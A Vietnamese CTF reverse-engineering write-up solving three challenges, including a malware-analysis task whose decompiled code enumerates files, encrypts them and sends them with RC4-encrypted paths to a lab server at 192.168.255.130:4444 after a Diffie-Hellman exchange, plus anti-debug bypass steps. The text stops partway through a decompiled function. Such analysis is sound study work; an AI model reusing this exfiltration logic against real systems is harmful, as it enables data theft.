# asm101
Bài cho 1 đoạn mã asm check như sau : 
```asm!
check_flag:
    sub esp, 4
    mov [esp], ecx

    test ecx, ecx
    jz fail

    mov eax, 0xA5A5F00D

    mov ecx, [esp]
    mov edx, [ecx+0]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0x2DB9FFD8
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+4]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0x61A5876C
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+8]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0xE973C190
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+12]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0xA79EBD1F
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+16]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0x984A61DC
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+20]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0xA1DE2F85
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+24]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0x6E1CED6C
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+28]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0x7E7957EC
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    mov edx, [ecx+32]
    xor edx, eax
    ror edx, 7
    add edx, 0x9E3779B9
    mov ecx, edx
    shr ecx, 16
    xor edx, ecx
    mov ecx, eax
    ror ecx, 11
    add edx, ecx
    cmp edx, 0xF7D801A2
    jne fail
    add eax, 0x6D2B79F5
    mov ecx, edx
    ror ecx, 3
    xor eax, ecx

    mov ecx, [esp]
    movzx edx, word ptr [ecx+36]
    xor edx, eax
    ror edx, 5
    add edx, 0x85EBCA6B
    mov ecx, edx
    shr ecx, 13
    xor edx, ecx
    mov ecx, eax
    shl ecx, 1
    add edx, ecx
    cmp edx, 0x0C4B6704
    jne fail

    mov ecx, [esp]
    cmp byte ptr [ecx+38], 0
    jne fail

    mov eax, 1
    add esp, 4
    ret

fail:
    xor eax, eax
    add esp, 4
    ret
```
Chương trình sẽ check 4 byte 1, 2 byte cuối check riêng, ta có thể mô phỏng lại với python:
```python=
        x2 = x ^ eax
        x3 = ror(x2, 7, 32)
        x5 = (x3 + 0x9E3779B9) & 0xffffffff
        x6 = x5 ^ (x5 >> 16) 
        x7 = (x6 + ror(eax, 11, 32)) & 0xffffffff
        eax =  (eax + 0x6D2B79F5) & 0xffffffff
        eax = eax ^ ror(target, 3, 32)
```
Từ đây ta có thể brute force để tìm flag 
```python=
import struct


def rol(val, bits, bit_size):
    return (val << bits % bit_size) & (2 ** bit_size - 1) | \
           ((val & (2 ** bit_size - 1)) >> (bit_size - (bits % bit_size)))


def ror(val, bits, bit_size):
    return  ((val & (2**bit_size-1)) >> bits%bit_size) | \
       (val << (bit_size-(bits%bit_size)) & (2**bit_size-1))



targets = [
    0x2DB9FFD8, 0x61A5876C, 0xE973C190, 0xA79EBD1F,
    0x984A61DC, 0xA1DE2F85, 0x6E1CED6C, 0x7E7957EC,
    0xF7D801A2
]


flag = bytearray()
eax = 0xA5A5F00D
for target in targets:
    for x in range(0, 0xffffffff):
        x2 = x ^ eax
        x3 = ror(x2, 7, 32)
        x5 = (x3 + 0x9E3779B9) & 0xffffffff
        x6 = x5 ^ (x5 >> 16) 
        x7 = (x6 + ror(eax, 11, 32)) & 0xffffffff
        if(x7 == target):
           flag.extend(x.to_bytes(4, "little"))
           eax =  (eax + 0x6D2B79F5) & 0xffffffff
           eax = eax ^ ror(target, 3, 32)
           print(hex(x))
           break



target_word = 0x0C4B6704
eax_shl_1 = (eax << 1) & 0xffffffff
for x in range(0, 0xffff):
    x2 = x ^ eax
    x3 = ror(x2, 5, 32)
    x4 = (x3 + 0x85EBCA6B) & 0xffffffff 
    x5 = x4 ^ (x4 >> 13 )
    x6 = (x5 + eax_shl_1) & 0xffffffff
    if( x6 == target_word ):
        flag.extend(x.to_bytes(2, "little"))
        break


print(f"Flag : {flag.decode('utf-8', errors='ignore')}")
```
Cái này thì chạy khá lâu, tầm 6 tiếng để ra flag, ta còn cách khác là đảo ngược lại : 
```python=
def rol(val, bits, bit_size):
    return (val << bits % bit_size) & (2 ** bit_size - 1) | \
           ((val & (2 ** bit_size - 1)) >> (bit_size - (bits % bit_size)))

def ror(val, bits, bit_size):
    return  ((val & (2**bit_size-1)) >> bits%bit_size) | \
       (val << (bit_size-(bits%bit_size)) & (2**bit_size-1))

targets = [
    0x2DB9FFD8, 0x61A5876C, 0xE973C190, 0xA79EBD1F,
    0x984A61DC, 0xA1DE2F85, 0x6E1CED6C, 0x7E7957EC,
    0xF7D801A2
]

flag = bytearray()
eax = 0xA5A5F00D

for target in targets:
    x6 = (target - ror(eax, 11, 32)) & 0xffffffff
    x5 = x6 ^ (x6 >> 16)
    x3 = (x5 - 0x9E3779B9) & 0xffffffff
    x2 = rol(x3, 7, 32)
    x = x2 ^ eax
    flag.extend(x.to_bytes(4, "little"))
    
    eax = (eax + 0x6D2B79F5) & 0xffffffff
    eax = eax ^ ror(target, 3, 32)

target_word = 0x0C4B6704
eax_shl_1 = (eax << 1) & 0xffffffff
x5 = (target_word - eax_shl_1) & 0xffffffff
x4 = x5 ^ (x5 >> 13) ^ (x5 >> 26)
x3 = (x4 - 0x85EBCA6B) & 0xffffffff
x2 = rol(x3, 5, 32)
x = (x2 ^ eax) & 0xffffffff

flag.extend(x.to_bytes(2, "little"))

print(f"Flag : {flag.decode('utf-8', errors='ignore')}")
```
Flag : 
![Screenshot 2026-09-18 012324](https://hackmd.io/_uploads/rkZAsFsKzg.png)
# crakme 
Bài cho 1 file pe 64 bit, check flag.
Hàm main:
```cpp=
__int64 __fastcall sub_7FF6B0E71EE0(__int64 a1, __int64 a2, char **initial_narrow_environment)
{
  int v3; // eax
  __m128i v4; // xmm1
  __m128i v5; // xmm1
  Stream *Stream; // rax
  size_t v7; // rax
  char n0xA; // cl
  size_t Size; // [rsp+30h] [rbp-D0h] BYREF
  void *Buf1; // [rsp+38h] [rbp-C8h] BYREF
  unsigned int v12[4]; // [rsp+40h] [rbp-C0h] BYREF
  char Buffer[256]; // [rsp+50h] [rbp-B0h] BYREF

  v3 = anti_debug(a1, a2, initial_narrow_environment);
  v12[0] = 0x6BDFD5ED;
  v12[1] = 0x408B602B;
  v12[2] = 1369484368;
  v12[3] = -2129740810;
  if ( v3 )
  {
    v4 = _mm_cvtsi32_si128((char)v3);
    v5 = _mm_unpacklo_epi8(v4, v4);
    *(__m128 *)v12 = _mm_xor_ps(
                       (__m128)_mm_loadu_si128((const __m128i *)v12),
                       (__m128)_mm_shuffle_epi32(_mm_unpacklo_epi16(v5, v5), 0));
  }
  memset(Buffer, 0, sizeof(Buffer));
  Buf1 = 0;
  LODWORD(Size) = 0;
  sub_7FF6B0E71020("Enter flag: ");
  Stream = _acrt_iob_func(0);
  if ( fgets(Buffer, 256, Stream) )
  {
    v7 = strlen(Buffer);
    if ( v7 )
    {
      do
      {
        n0xA = *((_BYTE *)&v12[3] + v7 + 3);
        if ( n0xA != 0xA && n0xA != 0xD )
          break;
        if ( --v7 >= 0x100 )
          _report_rangecheckfailure();
        Buffer[v7] = 0;
      }
      while ( v7 );
      if ( v7 )
        check((__int64)v12, (unsigned int)Buffer, (const CHAR *)(unsigned int)v7, (unsigned int)&Buf1, &Size);
    }
    sub_7FF6B0E71020("Wrong!\n");
  }
  return 0;
}
```
Kiểm tra initterm 
![image](https://hackmd.io/_uploads/HJUsCFiKMg.png)
ta có đoạn sẽ patch code,hook các hàm api.
Ví dụ , tại hàm `anti_debug`
![image](https://hackmd.io/_uploads/rJs8b5sYGe.png)
Nhìn có vẻ nói gọi hàm `CommConfigDialogA`
![image](https://hackmd.io/_uploads/B1hDWqotzg.png)
Nhưng thực chất nó là antidebug , đây là trick chính của chương trình, sau khi bật scylla lên thì ta dễ dàng bypass hàm này.
Với hàm check 
```cpp=
void __fastcall __noreturn check(
        __int64 a1,
        unsigned int Buffer,
        const CHAR *Size,
        unsigned int p_Buf1,
        size_t *p_Size)
{
  int v5; // edx
  __int64 v6; // rcx
  int v7; // edx
  __int64 v8; // rcx
  signed int Locale; // edx
  __int64 v10; // rcx
  int ExitCode; // eax
  const CHAR *dwFlags; // [rsp+20h] [rbp-E0h]
  ULONG cbIV; // [rsp+28h] [rbp-D8h]
  BCRYPT_ALG_HANDLE hAlgorithm; // [rsp+68h] [rbp-98h]
  int n808532504; // [rsp+70h] [rbp-90h]
  char v16; // [rsp+74h] [rbp-8Ch]
  ULONG dwTable[2]; // [rsp+78h] [rbp-88h]
  UCHAR pbOutput[4]; // [rsp+80h] [rbp-80h]
  int Sizea; // [rsp+84h] [rbp-7Ch]
  int Size_4; // [rsp+88h] [rbp-78h]
  UCHAR pbIV[16]; // [rsp+90h] [rbp-70h]
  WCHAR pszContext[4]; // [rsp+A0h] [rbp-60h]
  wchar_t String[8]; // [rsp+A8h] [rbp-58h]
  __int128 v24; // [rsp+B8h] [rbp-48h]
  int v25; // [rsp+C8h] [rbp-38h]
  WCHAR pszProperty[16]; // [rsp+D0h] [rbp-30h] BYREF

  *(__m128i *)pbIV = _mm_load_si128((const __m128i *)&xmmword_7FF6255E3380);
  Sizea = (int)Size;
  memset(pszProperty, 0, 28);
  v5 = 0;
  *(_DWORD *)pbOutput = 0x61014;
  hAlgorithm = (BCRYPT_ALG_HANDLE)0x323B3C3B3C343D16LL;
  n808532504 = 0x30313A18;
  v16 = 0;
  *(_QWORD *)pszContext = 0;
  *(_OWORD *)String = 0;
  v25 = 0;
  v24 = 0;
  do
  {
    v6 = v5++;
    pszContext[v6] = (char)(pbOutput[v6] ^ 0x55);
  }
  while ( pbOutput[v5] );
  pszContext[v5] = 0;
  v7 = 0;
  do
  {
    v8 = v7++;
    pszProperty[v8] = (char)(*((_BYTE *)&hAlgorithm + v8) ^ 0x55);
  }
  while ( *((_BYTE *)&hAlgorithm + v7) );
  pszProperty[v7] = 0;
  Locale = 0;
  do
  {
    v10 = Locale++;
    String[v10] = (char)(pbIV[v10] ^ 0x55);
  }
  while ( pbIV[Locale] );
  String[Locale] = 0;
  *(_QWORD *)dwTable = 0;
  hAlgorithm = 0;
  *(_DWORD *)pbOutput = 0;
  Size_4 = 0;
  *(_DWORD *)pbIV = 0xFC7F0A5E;
  *(_DWORD *)&pbIV[4] = 0x29BAA950;
  *(_DWORD *)&pbIV[8] = 0x75009AD4;
  *(_DWORD *)&pbIV[12] = 0x35AF890D;
  ExitCode = CompareStringA(Locale, Locale, Size, 0, dwFlags, cbIV);
  FatalExit(ExitCode);
}
```
Hàm này sẽ tự decode 1 số chuỗi như AES, chaining mode cbc,IV để chuẩn bị phần mã hóa bằng các hàm bcrypt.
Sau khi chương trình chạy đến phần `FatalExit(ExitCode);`.
Nó sẽ nhảy đến 1 phần khác trong hàm check , do ida không decompile được nên sẽ không thấy mã C.
![image](https://hackmd.io/_uploads/B1HIf9sKzl.png)
![image](https://hackmd.io/_uploads/Hy25fqiYGl.png)
Đầu tiên nó gọi `bcrypt_BCryptOpenAlgorithmProvider` để đăng kí `AES mode CBC`.
![image](https://hackmd.io/_uploads/Sy-VEcoKzl.png)
Ta sẽ lấy key ở hàm `bcrypt_BCryptGenerateSymmetricKey `
Ta có calling convention : 
```cpp=
NTSTATUS BCryptGenerateSymmetricKey(
  [in, out]       BCRYPT_ALG_HANDLE hAlgorithm,
  [out]           BCRYPT_KEY_HANDLE *phKey,
  [out, optional] PUCHAR            pbKeyObject,
  [in]            ULONG             cbKeyObject,
  [in]            PUCHAR            pbSecret,
  [in]            ULONG             cbSecret,
  [in]            ULONG             dwFlags
);
```
Thì cái `pbSecret` chính là cái key ta cần tìm ,do calling convention thì cái này nó sẽ nằm trên stack( tai vị trí `rsp+0x20`. :<<
![image](https://hackmd.io/_uploads/HJjWS5otGl.png)
Đến đây  đủ IV , key, cipher  rồi thì ném lên cyberchef
![image](https://hackmd.io/_uploads/S1rYM9oYzl.png)
# Operation D
Bài cho file pe 32 bit bị obfuscate nặng, file pcap và info.txt
![image](https://hackmd.io/_uploads/SkMwBZ3Ffx.png)
Sau 1 hồi lục lọi , thử deobfus không thành công, e đặt breakpoint vào các api và malware hay dùng
![image](https://hackmd.io/_uploads/Hkd48ZhFGx.png)
Thì nó có hit `NtAllocateVirtualMemory`, ở đây nó sẽ sửa vùng `01090000`, đặt hardware breakpoint ở đây.
Sau 1 vài lần ta thấy nó sẽ xuất hiện raw payload chứa code, data, iat ,...
![image](https://hackmd.io/_uploads/HJq6tZ3Yfl.png)
![image](https://hackmd.io/_uploads/rJto6bnYze.png)
Tiếp tục chạy file chương trình sẽ bị crash ở đây :<<
Sau khi dump ra thì rất khó phân tích , @@ các phân vùng bị trộn hết với nhau, không biết được nó gọi các api nên đến đây thì tắc .
![image](https://hackmd.io/_uploads/SkYX1MnFfg.png)
## file mới 
Sau khi được author cho file mới thì chỗ này không còn crash tại vị trí nêu trên , mà ở chỗ khác.
![image](https://hackmd.io/_uploads/B1-sccl9Mg.png)
Lúc này ta sẽ thấy chương trình sẽ sử dụng api `ntdll_NtQuerySystemInformation` để liệt kê các process, rồi nó sẽ đến với đoạn check phía trên
![image](https://hackmd.io/_uploads/rJW--Wecze.png)
Nếu `ECX` khác 0 thì nó sẽ ghi đè giá trị `36363636h` lên ` mov     dword ptr [ecx+8]` và `mov     dword ptr [edx+4]`, có lẽ đây là nguyên nhân khiến ta crash, tiếp tục debug sẽ thấy có thêm 3 vị trí tương tự , sửa lại luồng chương trình không đi vào đây , sau khi bypass xong , chương trình không còn crash 
![image](https://hackmd.io/_uploads/H1984bxqzl.png)
Lệnh jmp sau sẽ đi tiếp vào phần khởi tạo các thứ cho raw payload mà chương trình đã tạo trước đó( đúng hơn là nhảy đến loader , loader sẽ load cái raw payload( nguồn)), đến đây thì ta có thể debug payload rồi ^^.
## Phase 2
Khi debug thì chương trình vẫn sẽ nhảy vào các đoạn anti disass như file gốc .

![image](https://hackmd.io/_uploads/BJMrB-e5zg.png)
Logic chính: 
```cpp=
int __userpurge sub_F82380@<eax>(int ebx0@<ebx>, int a1, int a2, int a3, int a4)
{
  int (__cdecl *malloc1)(int); // esi
  _BYTE *v6; // eax
  _BYTE *v7; // edi
  unsigned int v8; // esi
  unsigned int n0x20; // eax
  unsigned int v10; // ecx
  int v11; // eax
  __m128 *v12; // edx
  unsigned int n16; // ecx
  unsigned int v14; // eax
  int v15; // esi
  __int64 pbBinary_1; // rdi
  __int64 pcchString_1; // kr00_8
  HCRYPTPROV phProv; // ecx
  __int64 v20; // rax
  __int64 v21; // rax
  CHAR *pszString; // eax
  int v23; // eax
  const char *v24; // eax
  int v25; // ecx
  unsigned int v26; // eax
  void (__cdecl *free)(int); // esi
  unsigned int len_path; // edi
  CHAR *v29; // esi
  const char *name_path; // ecx
  DWORD cbBinary_1; // edx
  const char **p_pbBinary_1; // edi
  CHAR *v33; // eax
  DWORD v34; // [esp+10h] [ebp-1B8h] BYREF
  int v35; // [esp+14h] [ebp-1B4h]
  unsigned int v36; // [esp+18h] [ebp-1B0h]
  const char **p_pbBinary; // [esp+1Ch] [ebp-1ACh]
  BYTE *pbBinary_2; // [esp+20h] [ebp-1A8h] BYREF
  DWORD cbBinary; // [esp+24h] [ebp-1A4h] BYREF
  unsigned int v40; // [esp+28h] [ebp-1A0h] BYREF
  _DWORD v41[3]; // [esp+2Ch] [ebp-19Ch] BYREF
  _DWORD v42[3]; // [esp+38h] [ebp-190h] BYREF
  int v43; // [esp+44h] [ebp-184h] BYREF
  int v44; // [esp+48h] [ebp-180h] BYREF
  DWORD pcchString; // [esp+4Ch] [ebp-17Ch] BYREF
  __int64 pbBinary; // [esp+50h] [ebp-178h] BYREF
  DWORD pcchString_2; // [esp+58h] [ebp-170h]
  unsigned int v48; // [esp+5Ch] [ebp-16Ch]
  __int64 v49; // [esp+60h] [ebp-168h]
  _DWORD v50[2]; // [esp+68h] [ebp-160h] BYREF
  BYTE pbBuffer[4]; // [esp+70h] [ebp-158h] BYREF
  DWORD v52; // [esp+74h] [ebp-154h] BYREF
  _BYTE pBdata[32]; // [esp+178h] [ebp-50h] BYREF
  _BYTE v54[20]; // [esp+198h] [ebp-30h] BYREF
  CPPEH_RECORD ms_exc; // [esp+1B0h] [ebp-18h]

  v43 = 0;
  v44 = 0;
  malloc1 = malloc1;
  v6 = (_BYTE *)malloc1(10);
  v7 = v6;
  if ( v6 )
  {
    *v6 = byte_F86098 ^ byte_F86240;
    v6[1] = byte_F86241 ^ byte_F86099;
    v6[2] = byte_F86242 ^ byte_F8609A;
    v6[3] = byte_F86243 ^ byte_F8609B;
    v6[4] = byte_F86244 ^ byte_F8609C;
    v6[5] = byte_F86245 ^ byte_F8609D;
    v6[6] = byte_F86246 ^ byte_F8609E;
    v6[7] = byte_F86247 ^ byte_F8609F;
    v6[8] = byte_F86248 ^ byte_F860A0;
    v6[9] = byte_F86249 ^ byte_F860A1;
  }
  v8 = malloc1(32);
  if ( v8 )
  {
    n0x20 = 0;
    v10 = v8 + 31;
    if ( (v8 > (unsigned int)&unk_F861B7 || v10 < (unsigned int)byte_F86198)
      && (v8 > (unsigned int)&unk_F861D7 || v10 < (unsigned int)byte_F861B8) )
    {
      do
      {
        *(__m128 *)(n0x20 + v8) = _mm_xor_ps(*(__m128 *)(n0x20 + 16277944), *(__m128 *)(n0x20 + 16277912));
        n0x20 += 16;
      }
      while ( n0x20 < 0x20 );
    }
    for ( ; n0x20 < 0x20; ++n0x20 )
      *(_BYTE *)(v8 + n0x20) = byte_F86198[n0x20] ^ byte_F861B8[n0x20];
  }
  v11 = malloc1(26);
  v12 = (__m128 *)v11;
  if ( v11 )
  {
    n16 = 0;
    v14 = v11 + 25;
    if ( (v12 > (__m128 *)&unk_F86095 || v14 < (unsigned int)&xmmword_F8607C)
      && (v12 > xmmword_F86265 || v14 < (unsigned int)&xmmword_F8624C) )
    {
      *v12 = _mm_xor_ps((__m128)xmmword_F8607C, (__m128)xmmword_F8624C);
      n16 = 16;
    }
    do
    {
      v12->m128_i8[n16] = *((_BYTE *)&xmmword_F8607C + n16) ^ *((_BYTE *)&xmmword_F8624C + n16);
      ++n16;
    }
    while ( n16 < 0x1A );
  }
  if ( off_F840C4(0, v12, v8, v7, 0, &v43) )
    return 1;
  v15 = off_F840BC(v43, &v44);
  off_F840B4(&v43);
  if ( v15 )
    return 1;
  if ( off_F840C0(v44, 0, 1, 0, 0, 0) )
  {
    off_F840C8(&v44);
    return 1;
  }
  pbBinary_1 = ((__int64 (*)(void))unk_F82190)();
  p_pbBinary = (const char **)HIDWORD(pbBinary_1);
  pcchString_1 = ((__int64 (__cdecl *)(_DWORD, _DWORD))unk_F82240)(pbBinary_1, HIDWORD(pbBinary_1));
  v40 = HIDWORD(pcchString_1);
  pcchString = pcchString_1;
  phProv = phProv;
  if ( !phProv )
  {
    // ;0xf0000000 -> CRYPT_VERIFYCONTEXT
    if ( !CryptAcquireContextW(&phProv, 0, 0, 1u, 0xF0000000) )
      goto LABEL_27;
    phProv = phProv;
  }
  if ( !CryptGenRandom(phProv, 8u, pbBuffer) )
LABEL_27:
    ExitProcess(1u);
  v20 = ((__int64 (__stdcall *)(_DWORD, DWORD, int, _DWORD))unk_F83770)(
          *(_DWORD *)pbBuffer,
          v52,
          (int)pbBinary_1 - 2,
          (unsigned __int64)(pbBinary_1 - 2) >> 32);
  pbBinary_2 = (BYTE *)((unsigned __int64)(v20 + 1) >> 32);
  cbBinary = v20 + 1;
  v21 = ((__int64 (__cdecl *)(DWORD, unsigned int, int, BYTE *, _DWORD, _DWORD))unk_F81F40)(
          pcchString,
          v40,
          (int)v20 + 1,
          pbBinary_2,
          pbBinary_1,
          HIDWORD(pbBinary_1));
  pbBinary = pbBinary_1;
  pcchString_2 = pcchString;
  v48 = v40;
  v49 = v21;
  pcchString = 0;
  if ( !CryptBinaryToStringA((const BYTE *)&pbBinary, 0x18u, 0x40000001u, 0, &pcchString) )
    goto LABEL_32;
  pszString = (CHAR *)malloc1(pcchString);
  HIDWORD(pbBinary_1) = pszString;
  if ( !pszString )
    goto LABEL_32;
  if ( !CryptBinaryToStringA((const BYTE *)&pbBinary, 0x18u, 0x40000001u, pszString, &pcchString) )
  {
    free(HIDWORD(pbBinary_1));
LABEL_32:
    HIDWORD(pbBinary_1) = 0;
  }
  ms_exc.registration.TryLevel = 0;
  pcchString = 0;
  ((void (__cdecl *)(int, _DWORD, DWORD *))sub_F81000)(v44, HIDWORD(pbBinary_1), &pcchString);
  if ( pcchString )
  {
    ((void (__fastcall *)(DWORD, _DWORD *))unk_F81E10)(pcchString, v50);
    ((void (__cdecl *)(_DWORD, _DWORD, DWORD, BYTE *, _DWORD, const char **))unk_F81F40)(
      v50[0],
      v50[1],
      cbBinary,
      pbBinary_2,
      pbBinary_1,
      p_pbBinary);
    v23 = ((int (__cdecl *)(int))unk_F810A0)(5);
    ((void (__cdecl *)(_BYTE *, int, int))sprintf)(v54, 17, v23);// Format K thành chuỗi hex: sprintf(v55, 17, "%llX", K)
    v24 = (const char *)build_fingerprint(ebx0, pbBinary_1, SHIDWORD(pbBinary_1));
    sha256((int)v24, strlen(v24), (int)pBdata);
    v40 = 0;
    v25 = emuarate_target1(&v40);
    v35 = v25;
    v26 = 0;
    free = (void (__cdecl *)(int))free;
    while ( 1 )                                 // duyệt từng file
    {
      v36 = v26;
      if ( v26 >= v40 )
        break;
      pbBinary_2 = 0;
      cbBinary = 0;
      p_pbBinary = (const char **)(v25 + 4 * v26);// index đếm vòng lặp file
      len_path = strlen(*p_pbBinary);
      encrypt_file((int *)&pbBinary_2, &cbBinary);// encrypt nội dung file
      v29 = base64(pbBinary_2, cbBinary, &v34); // base64 nội dung file encrypt
      name_path = *p_pbBinary;
      v41[0] = len_path;
      v41[1] = len_path;
      v41[2] = name_path;
      v42[0] = 32;
      v42[1] = 32;
      v42[2] = pBdata;                          // key từ fingerprint
      SystemFunction032(v41, v42);              // rc4 tên path 
      cbBinary_1 = len_path;
      p_pbBinary_1 = p_pbBinary;
      v33 = base64((const BYTE *)*p_pbBinary, cbBinary_1, &v52);
      ((void (__cdecl *)(int, CHAR *, DWORD *))sub_F81000)(v44, v33, &pcchString);// gửi base64 tên path bị rc4
      ((void (__cdecl *)(int, CHAR *, DWORD *))sub_F81000)(v44, v29, &pcchString);// gửi base64 file encrypt
      free = (void (__cdecl *)(int))free;
      free(*p_pbBinary_1);
      v26 = v36 + 1;
      v25 = v35;
    }
    free(v25);
    free(pcchString);
  }
  ms_exc.registration.TryLevel = -2;
  if ( v44 )
    off_F840C8(&v44);
  return 0;
}
```
Sau khi debug thì đây là logic của chương trình : 
Gọi `rpcrt4_RpcStringBindingComposeW ` tạo chuỗi binding RPC, rồi thực hiện kết nối mạng với ip : `192.168.255.130:4444`, theo giao thức diffle hellman.
Gọi ![image](https://hackmd.io/_uploads/S1OEMfecfx.png)
![image](https://hackmd.io/_uploads/HJUDffx5Gl.png)
Gọi `CryptGenRandom ` để tạo 8 byte ngẫu nhiên 
![image](https://hackmd.io/_uploads/Bk07EfeqMl.png)
Rồi đảm bảo bit cuối là `1`, số lẻ , rồi tính `v1 = 2 * (...) + 1`, tính giá trị $p = 2q + 1$, vòng lặp cuối sẽ kiểm tra nó có phải số nguyên tố không, nên `p` được dùng như modulus cho Diffie-Hellman.
![image](https://hackmd.io/_uploads/B1E_vzg9Me.png)
tiếp tục tạo 8 byte ngẫu nhiên `g` từ `CryptGenRandom`, `sub_402B70` đảm bảo ` g nằm trong khoảng [2, p - 2].`.
Hàm `mod_exp(base, exponent, modulus)` thực hiện phép toán $base^{exponent} \pmod{modulus}$. 
![image](https://hackmd.io/_uploads/rk28fQx9fg.png)
Payload gọi `CryptAcquireContextW` với flag `CRYPT_VERIFYCONTEXT`, sau đó gọi `CryptGenRandom` để sinh 8 byte ngẫu nhiên. Giá trị random này được rút gọn bằng phép modulo để tạo private key của client: `x = modulo_64(random, p - 2) + 1;`
Sau đó payload gọi hàm `mod_exp(base, exponent, modulus)` (`mod_exp(g, x, p)`) để tính public key của client: `A = g^x mod p`
Sau khi có `p`, `g` và public key `A`, chương trình đóng gói ba giá trị 64-bit này thành một buffer 0x18 byte:
```
struct {
    uint64_t p;
    uint64_t g;
    uint64_t A;
};
```
![image](https://hackmd.io/_uploads/H1_t47lcfg.png)
Buffer này được encode bằng `CryptBinaryToStringA` với flag `0x40000001`, tức Base64. Chuỗi Base64 sau đó được gửi qua RPC bằng hàm ` sub_400400(char a1)`
![image](https://hackmd.io/_uploads/rkOVrmgqfx.png)
Sau khi gửi xong , payload nhận lại 1 chuỗi base64, decode nó , đây chính là public key của server là `B`
![image](https://hackmd.io/_uploads/rJAor7x5Ml.png)
![image](https://hackmd.io/_uploads/ByQ8Ral9fx.png)
Sau đó tính : `K = B^x mod p` (v23), Đây là khóa chung giữa client và server theo Diffie-Hellman.
Sau đó , lưu lại K ,  ta đến hàm `thu_thap_thong_tin` :hàm này sẽ thu thập thông tin về máy tính rồi ghép thành một chuỗi.
```cpp=
BOOL __stdcall thu_thap_thong_tin(LPSTR lpBuffer, LPDWORD pcbBuffer)
{
  int v2; // ebp
  int (__cdecl *pMalloc)(int); // ebx
  int v4; // eax
  unsigned int v5; // edx
  unsigned int n0x20; // ecx
  unsigned int v7; // eax
  int v8; // eax
  __m128 *v9; // edx
  unsigned int n16; // ecx
  unsigned int v11; // eax
  void (__stdcall *v12)(_DWORD, __m128 *, _DWORD, _DWORD); // esi
  int v13; // eax
  __m128 *v14; // edx
  unsigned int n16_1; // ecx
  unsigned int v16; // eax
  int v17; // eax
  __m128 *v18; // edx
  unsigned int n16_2; // ecx
  unsigned int v20; // eax
  int **v21; // eax
  int *n6; // ecx
  int v23; // esi
  int v24; // edi
  int v25; // ebx
  int v26; // ecx
  int v27; // eax
  int v28; // eax
  __m128 *v29; // edx
  unsigned int n16_3; // ecx
  unsigned int v31; // eax
  int v32; // esi
  int v33; // edi
  int v34; // eax
  __m128 *v35; // edx
  unsigned int n16_4; // ecx
  unsigned int v37; // eax

  *(_DWORD *)(v2 - 10560) = 64;
  pGetComputerNameA(v2 - 124, v2 - 10560);
  pMalloc = ::pMalloc;
  v4 = ::pMalloc(45);
  v5 = v4;
  if ( v4 )
  {
    n0x20 = 0;
    v7 = v4 + 44;
    if ( v5 <= (unsigned int)&unk_18E60F4 && v7 >= (unsigned int)byte_18E60C8 )
      goto LABEL_56;
    if ( v5 <= (unsigned int)&unk_18E6194 && v7 >= (unsigned int)byte_18E6168 )
      goto LABEL_56;
    do
    {
      *(__m128 *)(n0x20 + v5) = _mm_xor_ps(*(__m128 *)(n0x20 + 26108264), *(__m128 *)(n0x20 + 26108104));
      n0x20 += 16;
    }
    while ( n0x20 < 0x20 );
    if ( n0x20 < 0x2D )
    {
LABEL_56:
      do
      {
        *(_BYTE *)(v5 + n0x20) = byte_18E60C8[n0x20] ^ byte_18E6168[n0x20];
        ++n0x20;
      }
      while ( n0x20 < 0x2D );
    }
  }
  if ( !off_18E4034(0x80000002, v5, 0) )
  {
    *(_DWORD *)(v2 - 10560) = 4;
    v8 = pMalloc(26);
    v9 = (__m128 *)v8;
    if ( v8 )
    {
      n16 = 0;
      v11 = v8 + 25;
      if ( (v9 > (__m128 *)&unk_18E6165 || v11 < (unsigned int)&xmmword_18E614C)
        && (v9 > (__m128 *)&unk_18E6079 || v11 < (unsigned int)&xmmword_18E6060) )
      {
        n16 = 16;
        *v9 = _mm_xor_ps((__m128)xmmword_18E614C, (__m128)xmmword_18E6060);
      }
      do
      {
        v9->m128_i8[n16] = *((_BYTE *)&xmmword_18E614C + n16) ^ *((_BYTE *)&xmmword_18E6060 + n16);
        ++n16;
      }
      while ( n16 < 0x1A );
    }
